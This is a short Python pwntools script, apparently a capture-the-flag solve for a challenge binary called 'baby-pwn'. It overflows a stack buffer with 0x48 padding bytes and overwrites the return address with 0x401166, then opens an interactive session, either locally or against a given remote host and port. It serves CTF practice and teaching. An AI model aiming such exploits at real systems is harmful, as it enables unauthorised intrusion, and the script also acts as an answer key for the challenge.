from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./baby-pwn"
exe = context.binary = ELF(_path, checksec=False)
_arch = 64

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'a' * 0x48
    payload += p(0x401166)
    _sendline(b'Enter some text: ', payload)
    check()

if __name__ == "__main__":
    main()
